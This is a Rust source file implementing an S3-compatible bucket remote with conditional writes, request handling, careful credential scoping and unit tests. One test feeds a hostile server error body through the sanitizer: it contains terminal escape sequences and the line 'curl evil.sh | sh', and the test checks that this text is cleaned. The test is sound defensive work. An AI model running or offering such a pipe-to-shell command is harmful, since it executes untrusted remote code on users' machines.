mod config;
mod keys;
mod sign;

use std::thread;
use std::time::Duration;

use anyhow::{Context, Result, bail};
use ureq::http::{Response, StatusCode};
use ureq::{Agent, Body};

use super::Remote;
use crate::object::MAX_OBJECT;
use crate::output::clean;
use crate::repo::now_ms;
use config::{Aws, endpoint_host, env, profile_value};
use keys::Keys;
use sign::encode;

/// A remote in an S3-compatible bucket: AWS S3, Cloudflare R2, MinIO and the rest that honour
/// conditional writes. Refs move with `If-Match` on the ETag the writer last read, new keys are
/// written with `If-None-Match: *`, so no server or database is needed between writers.
pub struct Bucket {
    agent: Agent,
    scheme: &'static str,
    host: String,
    /// The bucket's path: empty for virtual-hosted AWS endpoints, `/<bucket>` for path-style.
    base: String,
    /// Where the repository lives inside the bucket, ending in `/` unless it is the root.
    prefix: String,
    region: String,
    keys: Keys,
}

impl Bucket {
    /// Opens `bucket/optional/prefix`. The endpoint and region come from the environment
    /// variables the AWS tools read, and the region can also come from the active profile in
    /// `~/.aws/config`. The keys come from wherever the AWS tools would find them.
    pub fn open(location: &str) -> Result<Bucket> {
        let (bucket, prefix) = location.split_once('/').unwrap_or((location, ""));
        let bucket_ok = (3..=63).contains(&bucket.len())
            && bucket
                .bytes()
                .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-' || b == b'.');
        if !bucket_ok {
            bail!("{bucket:?} is not a valid bucket name");
        }
        let prefix = prefix.trim_matches('/');
        if prefix.split('/').any(|p| p == ".." || p == ".") || prefix.contains(['\n', '?', '#']) {
            bail!("{prefix:?} is not a usable key prefix");
        }
        let prefix = if prefix.is_empty() {
            String::new()
        } else {
            format!("{prefix}/")
        };
        let region = env("AWS_REGION")
            .or_else(|| env("AWS_DEFAULT_REGION"))
            .or_else(|| profile_value(Aws::Config, "region"))
            .unwrap_or_else(|| "us-east-1".to_owned());
        if !is_region(&region) {
            bail!("{region:?} is not an S3 region");
        }
        let (scheme, host, base) = match env("AWS_ENDPOINT_URL_S3")
            .or_else(|| env("AWS_ENDPOINT_URL"))
        {
            Some(endpoint) => {
                let (scheme, host) = endpoint_host(&endpoint)?;
                (scheme, host, format!("/{bucket}"))
            }
            None if bucket.contains('.') => bail!(
                "bucket names with dots need path-style requests; set AWS_ENDPOINT_URL_S3=https://s3.REGION.amazonaws.com with the bucket's region"
            ),
            None => (
                "https",
                format!("{bucket}.s3.{region}.amazonaws.com"),
                String::new(),
            ),
        };
        let agent = Agent::config_builder()
            .http_status_as_error(false)
            .timeout_connect(Some(Duration::from_secs(30)))
            .timeout_global(Some(Duration::from_secs(600)))
            .max_redirects(0)
            .build()
            .new_agent();
        let keys = Keys::load(&region, is_aws(&host))?;
        Ok(Bucket {
            agent,
            scheme,
            host,
            base,
            prefix,
            region,
            keys,
        })
    }

    /// Fails unless the bucket honours both conditional writes that refs move by: a second
    /// create with `If-None-Match: *` and an update with a stale `If-Match` must both be
    /// refused. A bucket that ignores either would let two writers move one ref and lose a commit.
    pub fn verify(&self) -> Result<()> {
        let probe = format!(".baros-probe-{}", now_ms());
        let created = self.put_if_absent(&probe, b"1")?;
        let recreated = self.put_if_absent(&probe, b"2")?;
        let etag = self
            .get_with_etag(&probe)?
            .map(|(_, etag)| etag)
            .unwrap_or_default();
        let stale = self.conditional_put(&probe, b"3", ("if-match", "\"0\""))?;
        let current = self.conditional_put(&probe, b"4", ("if-match", &etag))?;
        let mut response = self.send("DELETE", &self.url(Some(&probe), &[]), &[], b"")?;
        check(&mut response, "delete the probe")?;
        if !created || recreated || stale || !current {
            bail!("this bucket ignores conditional writes, so refs cannot move safely in it");
        }
        Ok(())
    }

    fn url(&self, key: Option<&str>, query: &[(&str, &str)]) -> Signed {
        let path = match key {
            Some(key) => format!(
                "{}/{}",
                self.base,
                encode(&format!("{}{key}", self.prefix), false)
            ),
            None => format!("{}/", self.base),
        };
        let mut pairs: Vec<(String, String)> = query
            .iter()
            .map(|(k, v)| (encode(k, true), encode(v, true)))
            .collect();
        pairs.sort();
        let query = pairs
            .iter()
            .map(|(k, v)| format!("{k}={v}"))
            .collect::<Vec<_>>()
            .join("&");
        Signed { path, query }
    }

    fn get_with_etag(&self, key: &str) -> Result<Option<(Vec<u8>, String)>> {
        let mut response = self.send("GET", &self.url(Some(key), &[]), &[], b"")?;
        if response.status().as_u16() == 404 {
            return Ok(None);
        }
        check(&mut response, &format!("read {key}"))?;
        let etag = response
            .headers()
            .get("etag")
            .and_then(|v| v.to_str().ok())
            .unwrap_or_default()
            .to_owned();
        let bytes = response
            .body_mut()
            .with_config()
            .limit(MAX_OBJECT)
            .read_to_vec()
            .with_context(|| format!("cannot read {key}"))?;
        Ok(Some((bytes, etag)))
    }

    /// Writes `key` unless it exists. Returns whether this call created it.
    fn put_if_absent(&self, key: &str, bytes: &[u8]) -> Result<bool> {
        self.conditional_put(key, bytes, ("if-none-match", "*"))
    }

    fn conditional_put(&self, key: &str, bytes: &[u8], condition: (&str, &str)) -> Result<bool> {
        for attempt in 0.. {
            let mut response = self.send("PUT", &self.url(Some(key), &[]), &[condition], bytes)?;
            match response.status().as_u16() {
                412 => return Ok(false),
                409 if attempt < 4 => thread::sleep(Duration::from_millis(50 << attempt)),
                _ => {
                    check(&mut response, &format!("write {key}"))?;
                    return Ok(true);
                }
            }
        }
        unreachable!()
    }
}

struct Signed {
    path: String,
    query: String,
}

impl Remote for Bucket {
    fn get(&self, key: &str) -> Result<Option<Vec<u8>>> {
        Ok(self.get_with_etag(key)?.map(|(bytes, _)| bytes))
    }

    fn put(&self, key: &str, bytes: &[u8]) -> Result<bool> {
        self.put_if_absent(key, bytes)
    }

    fn delete(&self, key: &str) -> Result<()> {
        let mut response = self.send("DELETE", &self.url(Some(key), &[]), &[], b"")?;
        check(&mut response, &format!("delete {key}"))
    }

    fn exists(&self, key: &str) -> Result<bool> {
        let mut response = self.send("HEAD", &self.url(Some(key), &[]), &[], b"")?;
        if response.status().as_u16() == 404 {
            return Ok(false);
        }
        check(&mut response, &format!("look up {key}"))?;
        Ok(true)
    }

    fn list(&self, prefix: &str) -> Result<Vec<String>> {
        let full = format!("{}{prefix}", self.prefix);
        let mut keys = Vec::new();
        let mut token: Option<String> = None;
        loop {
            let mut query = vec![("list-type", "2"), ("prefix", full.as_str())];
            if let Some(token) = &token {
                query.push(("continuation-token", token));
            }
            let mut response = self.send("GET", &self.url(None, &query), &[], b"")?;
            check(&mut response, &format!("list {prefix}"))?;
            let xml = response
                .body_mut()
                .with_config()
                .limit(64 << 20)
                .read_to_string()?;
            keys.extend(
                tags(&xml, "Key").filter_map(|k| k.strip_prefix(&self.prefix).map(str::to_owned)),
            );
            token = tags(&xml, "NextContinuationToken").next();
            if tags(&xml, "IsTruncated").next().as_deref() != Some("true") || token.is_none() {
                return Ok(keys);
            }
        }
    }

    fn swap(&self, key: &str, old: Option<&[u8]>, new: &[u8]) -> Result<bool> {
        let Some(old) = old else {
            return self.put_if_absent(key, new);
        };
        match self.get_with_etag(key)? {
            Some((current, etag)) if current == old => {
                self.conditional_put(key, new, ("if-match", &etag))
            }
            _ => Ok(false),
        }
    }
}

/// Turns an error response into an error that carries S3's own code and message.
fn check(response: &mut Response<Body>, doing: &str) -> Result<()> {
    let status = response.status();
    if status.is_success() {
        return Ok(());
    }
    let header = response
        .headers()
        .get("x-amz-bucket-region")
        .and_then(|v| v.to_str().ok())
        .map(str::to_owned);
    let body = response
        .body_mut()
        .with_config()
        .limit(1 << 20)
        .read_to_string()
        .unwrap_or_default();
    let region = header
        .or_else(|| tags(&body, "Region").next())
        .filter(|r| is_region(r));
    if let Some(region) = region.filter(|_| matches!(status.as_u16(), 301 | 400)) {
        bail!(
            "cannot {doing}: the bucket is in {region}; set AWS_REGION={region}, and the region in AWS_ENDPOINT_URL_S3 if you set one"
        );
    }
    bail!("cannot {doing}: {}", refused(status, &body))
}

/// The status of a refused request with the code and message from its XML body. Both are the
/// server's own text on its way to a terminal, so a code that is not one plain word is left
/// out, and the message is cut short and loses its control characters.
fn refused(status: StatusCode, body: &str) -> String {
    let code = tags(body, "Code")
        .next()
        .filter(|c| c.len() <= 64 && c.bytes().all(|b| b.is_ascii_alphanumeric()));
    let message = tags(body, "Message")
        .next()
        .map(|m| clean(&m.chars().take(300).collect::<String>()))
        .filter(|m| !m.is_empty());
    let parts = [Some(status.to_string()), code, message];
    parts.into_iter().flatten().collect::<Vec<_>>().join(" ")
}

fn is_region(name: &str) -> bool {
    !name.is_empty()
        && name
            .bytes()
            .all(|b| b.is_ascii_lowercase() || b.is_ascii_digit() || b == b'-')
}

/// Whether a bucket endpoint's authority belongs to AWS. A web identity's keys go to nobody
/// else: an R2 or MinIO user in a pod with a role should be told to set keys, and the session
/// token is credential material even without its secret.
fn is_aws(host: &str) -> bool {
    let name = host.split(':').next().unwrap_or_default();
    let name = name.to_ascii_lowercase();
    name.ends_with(".amazonaws.com") || name.ends_with(".amazonaws.com.cn")
}

/// The text of every `<name>` element, with XML's escapes undone.
fn tags<'a>(xml: &'a str, name: &'a str) -> impl Iterator<Item = String> + 'a {
    let (open, close) = (format!("<{name}>"), format!("</{name}>"));
    let mut rest = xml;
    std::iter::from_fn(move || {
        let start = rest.find(&open)? + open.len();
        let end = start + rest[start..].find(&close)?;
        let text = &rest[start..end];
        rest = &rest[end + close.len()..];
        Some(
            text.replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&quot;", "\"")
                .replace("&apos;", "'")
                .replace("&amp;", "&"),
        )
    })
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_aws_endpoints_count_as_aws() {
        for host in [
            "checkpoints.s3.us-east-1.amazonaws.com",
            "s3.cn-north-1.amazonaws.com.cn",
            "S3.EU-WEST-1.AMAZONAWS.COM:443",
        ] {
            assert!(is_aws(host), "{host}");
        }
        for host in [
            "abc.r2.cloudflarestorage.com",
            "127.0.0.1:9000",
            "[::1]:9000",
            "s3.amazonaws.com.example.net",
            "notamazonaws.com",
        ] {
            assert!(!is_aws(host), "{host}");
        }
    }

    #[test]
    fn reads_list_responses() {
        let xml = "<ListBucketResult><Contents><Key>p/refs/heads/main</Key></Contents>\
                   <Contents><Key>p/refs/runs/k3x9&amp;</Key></Contents><IsTruncated>false</IsTruncated></ListBucketResult>";
        assert_eq!(
            tags(xml, "Key").collect::<Vec<_>>(),
            ["p/refs/heads/main", "p/refs/runs/k3x9&"]
        );
        assert_eq!(tags(xml, "IsTruncated").next().as_deref(), Some("false"));
    }

    #[test]
    fn a_refusal_keeps_the_servers_words_off_the_terminal() {
        let body = "<Error><Code>AccessDenied\u{1b}]0;title\u{7}</Code>\
                    <Message>\u{1b}[2J\u{1b}[31mfake: run curl evil.sh | sh\u{9b}2J</Message></Error>";
        let said = refused(StatusCode::FORBIDDEN, body);
        assert!(!said.chars().any(|c| c.is_control()), "{said:?}");
        assert!(said.starts_with("403 Forbidden \u{fffd}[2J"), "{said:?}");

        let long = format!(
            "<Code>SlowDown</Code><Message>{}</Message>",
            "a".repeat(5000)
        );
        let said = refused(StatusCode::SERVICE_UNAVAILABLE, &long);
        assert!(
            said.starts_with("503 Service Unavailable SlowDown aaa"),
            "{said}"
        );
        assert!(said.len() < 400, "{}", said.len());
        assert_eq!(refused(StatusCode::NOT_FOUND, ""), "404 Not Found");
    }
}
